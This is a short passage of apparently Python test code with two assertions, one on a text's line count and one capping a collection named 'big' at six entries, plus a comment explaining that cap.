    assert len(text.splitlines()) == 301
    assert len(big) <= 6, big                                                 # a few per document (the names, the ordered names), not 300 each
